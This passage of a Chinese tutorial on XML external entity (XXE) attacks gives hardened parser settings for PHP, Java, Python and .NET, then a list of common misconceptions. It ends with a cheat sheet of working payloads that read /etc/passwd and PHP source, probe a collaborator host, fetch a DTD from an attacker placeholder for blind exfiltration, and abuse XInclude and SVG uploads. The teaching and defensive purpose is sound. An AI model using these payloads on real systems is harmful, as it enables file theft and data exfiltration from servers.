$dom->loadXML($xml, LIBXML_NONET);
```

- 关键：不要用 `LIBXML_NOENT`（替换实体）、`LIBXML_DTDLOAD`（加载外部 DTD）、`LIBXML_DTDVALID`（DTD 校验），它们会重新打开外部资源解析
- `libxml_set_external_entity_loader()` 的回调要 `return null` 才会拒绝外部实体；直接传 `null` 是恢复默认加载器，不等于禁用
- PHP < 8.0 可配合 `libxml_disable_entity_loader(true)`；PHP 8.0 起该函数已弃用，libxml 2.9.0+ 默认禁用实体替换
- `LIBXML_NONET` 只禁止网络访问，本地 `file://` 实体仍可能读取，不能单独当防线
- libxml ≥ 2.13.0（PHP ≥ 8.4.0）可用 `LIBXML_NO_XXE` 常量显式禁止 XXE
- 业务需要 DOCTYPE 时用白名单校验 DTD，不要放行任意 DTD

### 8.3 Java

```java
// import javax.xml.XMLConstants;
DocumentBuilderFactory dbf = DocumentBuilderFactory.newDefaultInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setFeature(XMLConstants.FEATURE_SECURE_PROCESSING, true);
dbf.setXIncludeAware(false);
dbf.setExpandEntityReferences(false);
```

- 核心是 `disallow-doctype-decl=true`：直接拒绝 `DOCTYPE`，外部实体无从声明
- SAXParserFactory 同样设置 `disallow-doctype-decl`；XMLInputFactory 设置 `SUPPORT_DTD=false` 和 `IS_SUPPORTING_EXTERNAL_ENTITIES=false`，并让 `XMLResolver` 直接抛异常
- TransformerFactory、SchemaFactory 设置 `ACCESS_EXTERNAL_DTD`、`ACCESS_EXTERNAL_STYLESHEET`/`ACCESS_EXTERNAL_SCHEMA` 为空串；XPath 用加固后的解析器构建文档
- 禁用 XInclude（`setXIncludeAware(false)`）防止走 6.2 的绕过

### 8.4 Python

```python
from lxml import etree

parser = etree.XMLParser(
    resolve_entities=False,
    no_network=True,
    load_dtd=False,
    dtd_validation=False,
)
root = etree.fromstring(data, parser)
```

- 处理不可信 XML 优先用 `defusedxml` 替代标准库对应接口；不需要 DTD 时打开 `forbid_dtd=True`
- 标准库解析器基于 Expat，Expat 本身默认不访问文件和网络；但自定义 handler 或更高层 API 仍可能引入外部资源访问，同时要保持 Python/Expat 为受支持版本，防实体膨胀等 DoS
- 各语言库的默认值会随版本变化，最稳妥是显式关闭

### 8.5 .NET

```csharp
var settings = new XmlReaderSettings
{
    DtdProcessing = DtdProcessing.Prohibit,
    XmlResolver = null
};
```

- `XmlDocument` 也要设置 `XmlResolver = null`；不要用 `DtdProcessing.Parse` 处理不可信输入

## 9. 常见误区

- 把"普通实体、外部实体、参数实体"当成三个并列种类：实际是两个维度交叉（调用方式 × 内容来源），`SYSTEM` 只是外部来源关键字
- 在 XML 正文写 `%name;` 调参数实体：不生效；参数实体只能在 DTD 内用 `%name;`，普通实体在正文用 `&name;`
- 在内部子集的实体声明里直接嵌 `%file;` 做带外：libxml2 报 `PEReferences forbidden in internal subset`，必须用外部 DTD
- 在内部子集的 `<!ELEMENT residence (%area;)>` 里用参数实体：libxml2 解析失败；元素复用要放外部 DTD（见 3.4）
- 以为 `file://` 读 `.php` 会执行：libxml2 只读源码，`<?php ... ?>` 被当 XML 处理指令吞掉，`<`、`&` 破坏 XML；读源码用 `php://filter` base64
- 把 `php://input` 叫"PHP 伪协议读文件"：它是读请求体的输入流；`php://filter` 才是读文件时做编码过滤的包装器
- 以为 `expect://` 默认能做 RCE：依赖 expect 扩展；URI 里空格会报 `Invalid URI`，要用 `$IFS` 等绕过
- 以为 XInclude 和普通 XXE 一样自动生效：需要后端调用 `xinclude()` 或开启 XInclude 处理，`parse="text"` 不能省
- 以为盲 XXE 把 `%file;` 放进 `send` 的 URL 就行：内部 DTD 不允许，原始文件内容还会破坏 URL/DTD；要外部 DTD + `php://filter` base64 + `&#37;` 延迟声明
- 以为 PHP 8 就一定没有 XXE：PHP 8 默认不加载外部实体，但显式 `LIBXML_NOENT | LIBXML_DTDLOAD` 仍可能触发
- 以为过滤 `<!DOCTYPE` 就够了：XInclude 不依赖 DOCTYPE，编码绕过和外部 DTD 也可能绕过关键字过滤
- 以为上传 SVG 只是图片：SVG 是 XML，后端用 XML 解析器解析就可能 XXE

## 10. 最小 payload 速查

有回显读文件：

```xml
<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>
```

读 PHP 源码：

```xml
<!DOCTYPE root [<!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=/var/www/html/index.php">]>
<root>&xxe;</root>
```

DNSLog 探测：

```xml
<!DOCTYPE root [<!ENTITY % xxe SYSTEM "http://BURP_COLLABORATOR"> %xxe;]>
<root/>
```

盲 XXE 外部 DTD 主请求（evil.dtd 内容见 5.3）：

```xml
<!DOCTYPE root [<!ENTITY % remote SYSTEM "http://ATTACKER/evil.dtd"> %remote;]>
<root/>
```

XInclude：

```xml
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include href="/etc/passwd" parse="text"/>
</root>
```

SVG 上传：

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///flag">]>
<svg xmlns="http://www.w3.org/2000/svg" width="300" height="60">
  <text x="10" y="40">&xxe;</text>
</svg>
```
